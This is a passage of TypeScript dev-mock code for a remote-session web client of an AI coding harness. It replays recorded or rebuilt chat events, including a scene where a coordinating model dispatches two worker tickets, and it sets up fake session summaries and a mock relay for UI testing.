 */
/**
 * The worker scene of the TUI capture qa-3d U120-05 (two dispatched workers running, #2347), as
 * ChatEvents: the harness feed that produced the capture wasn't recorded, so this one is
 * rebuilt from the capture's text. `t0` is when the prompt was sent.
 */
export function workerScene(t0: number): { at_ms: number; event: ChatEvent }[] {
  const m = 'msg_w1'
  const ev = (dt: number, event: ChatEvent) => ({ at_ms: t0 + dt, event })
  const worker = (task_id: number, name: string) => ({ task_id, name, role: 'amp:amp-worker-backend', state: 'running' as const,
    model: 'wf-1', started_at_ms: t0 + 900 })
  return [
    ev(0, { type: 'user_message', prompt_id: 'p_w1', text: 'dispatch both', origin: 'local', device_id: null, device_name: null }),
    ev(0, { type: 'run_start', run_id: 'run_w1', prompt_id: 'p_w1' }),
    ev(10, { type: 'message_start', message_id: m, model: 'boss-1', provider: 'boss' }),
    ev(200, { type: 'thinking_delta', message_id: m, delta: 'Both tickets are ready; dispatch them together.' }),
    ev(600, { type: 'message_end', message_id: m, stop_reason: 'tool_use', error: null, model: 'boss-1', provider: 'boss',
      usage: { input_tokens: 7400, output_tokens: 120, cache_read_tokens: 0, cache_write_tokens: 0, cost_usd_micros: 0 } }),
    ev(610, { type: 'tool_start', message_id: m, tool_call_id: 'c_218', name: 'amp_run_ticket', arguments_json: '{"task_id":218}', truncated: false }),
    ev(611, { type: 'tool_start', message_id: m, tool_call_id: 'c_219', name: 'amp_run_ticket', arguments_json: '{"task_id":219}', truncated: false }),
    ev(900, { type: 'notice', level: 'info', code: null, text: '▶ worker started  #218 Add the clamp helper with a fairly long… · QA3d epic › Watch workers · worker-backend (wf-1)' }),
    ev(901, { type: 'notice', level: 'info', code: null, text: '▶ worker started  #219 Write the README line · QA3d epic › Watch workers · worker-backend (wf-1)' }),
    ev(902, { type: 'worker_status', workers: [worker(218, 'Add the clamp helper with a fairly long ticket name to test cuts'), worker(219, 'Write the README line')] }),
  ]
}

export function devMockDeps(kind: string = '1', stream?: { at_ms: number; event: ChatEvent }[], opts: { cut?: number; scene?: string; offline?: boolean } = {}): RemoteDeps {
  const now = Date.now()
  const others: SessionSummary[] = [
    { session_id: 'rs_OtherSessionBBBBBBBBBB', harness_id: 'h-other', harness_fp_display: '8F1D-02AA-71C3-9E40', host: 'build-box',
      os: 'linux', harness_version: '0.4.0', project: { id: 158, name: 'QA 2365 plan' }, online: false, viewers: 0, workers_running: 0,
      started_at_ms: now - 5 * 3_600_000, expires_at_ms: now + 7 * 3_600_000, last_activity_at_ms: now - 42 * 60_000, protocol_version: 1,
      state: 'active', end_reason: null, ended_at_ms: null, model: 'openai/gpt-5.5', ticket: { id: 2389, name: 'Sessions list with ended sessions' },
      devices: [{ device_id: 'd-pixel', name: 'Chrome on Pixel 9', paired_at_ms: now - 3 * 86_400_000, expires_at_ms: now + 27 * 86_400_000 }] },
    { session_id: 'rs_EndedSessionCCCCCCCCCC', harness_id: 'h-old', harness_fp_display: '41B0-77E2-0C5A-D913', host: 'jacobs-mbp',
      os: 'macos', harness_version: '0.3.9', project: { id: 2, name: 'AMP' }, online: false, viewers: 0, workers_running: 0,
      started_at_ms: now - 30 * 3_600_000, expires_at_ms: now - 18 * 3_600_000, last_activity_at_ms: now - 26 * 3_600_000, protocol_version: 1,
      state: 'ended', end_reason: 'idle', ended_at_ms: now - 25 * 3_600_000, model: 'anthropic/claude-opus-5-5', ticket: null, devices: [] },
  ]
  let replay: { at_ms: number; event: ChatEvent }[] | undefined
  if (kind === 'parity') {
    if (opts.scene === 'workers') replay = workerScene(now - 3_400)
    else if (stream?.length) {
      // Replay the recorded feed as if it had just happened (cut part way to see a run in flight).
      const cut = opts.cut && opts.cut > 0 ? stream.slice(0, opts.cut) : stream
      const shift = now - 1_500 - cut[cut.length - 1].at_ms
      replay = cut.map(e => ({ at_ms: e.at_ms + shift, event: e.event }))
    }
  }
  const relay = replay
    ? new MockRelay({ stream: replay, others, online: !opts.offline, status: { model: 'faux/faux-1', context_pct: 4, cost_usd_micros: 177_000,
        project: { id: 158, name: 'QA 2365 plan' }, ticket_id: 514, branch: 'remote-m1', workers_running: opts.scene === 'workers' ? 2 : 0 } })
    : new MockRelay({ seed: true, others, history: { entries: historyEntries(12), pageEntries: 6 }, slash: true, attach: true, questions: true, status: { plan_approval: { yours: 1, others: 0 } } })
  // Stopped inside a run (a cut replay, the worker scene): the fake harness is busy.
  const open = replay?.reduce<string | null>((run, e) => e.event.type === 'run_start' ? e.event.run_id : e.event.type === 'run_end' ? null : run, null)
  if (open) relay.markRunning(open)
  // `VITE_MOCK_DEVICE=<scenario>` (dev only): an unpaired browser asking for approval in AMP (#6318,
  // mockDeviceApproval.ts). Not a query parameter: the session page drops its URL's query at load.
  const device = (import.meta.env.VITE_MOCK_DEVICE || null) as MockDeviceScenario | null
  return {
    transport: mockTransport(relay), crypto: mockCrypto({ paired: !pairingLinkFor(MOCK_SESSION_ID) && !device }), mock: true,
    approval: mockDeviceApproval(relay, device ?? 'approve'),
  }
}

/**
 * Dev wiring for `VITE_REMOTE_MOCK=parity2388` (#2388): the run recorded from the real harness
 * (parity2388.json) with the status its remote link sent. `cut` stops the replay after that many
 * events (a compaction in flight); `workers` adds the recorded worker_status of two real workers.
 */
export function devMockDeps2388(rec: { status: SessionStatus; stream: { at_ms: number; event: ChatEvent }[]; workers: { at_ms: number; event: ChatEvent } },
  opts: { cut?: number; workers?: boolean } = {}): RemoteDeps {
  const now = Date.now()
  const cut = opts.cut && opts.cut > 0 ? rec.stream.slice(0, opts.cut) : rec.stream
  const shift = now - 1_500 - cut[cut.length - 1].at_ms
  const replay = cut.map(e => ({ at_ms: e.at_ms + shift, event: e.event }))
  let status = rec.status
  if (opts.workers && rec.workers.event.type === 'worker_status') {
    // As captured: both workers running for 2 s.
    const started = now - 2_400
    replay.push({ at_ms: now - 400, event: { ...rec.workers.event, workers: rec.workers.event.workers.map(w => ({ ...w, started_at_ms: started })) } })
    status = { ...status, workers_running: rec.workers.event.workers.length }
  }
  const relay = new MockRelay({ stream: replay, status })
  const open = replay.reduce<string | null>((run, e) => e.event.type === 'run_start' ? e.event.run_id : e.event.type === 'run_end' ? null : run, null)
  if (open || opts.workers) relay.markRunning(open ?? 'run_workers')
  return { transport: mockTransport(relay), crypto: mockCrypto({ paired: true }), mock: true }
}
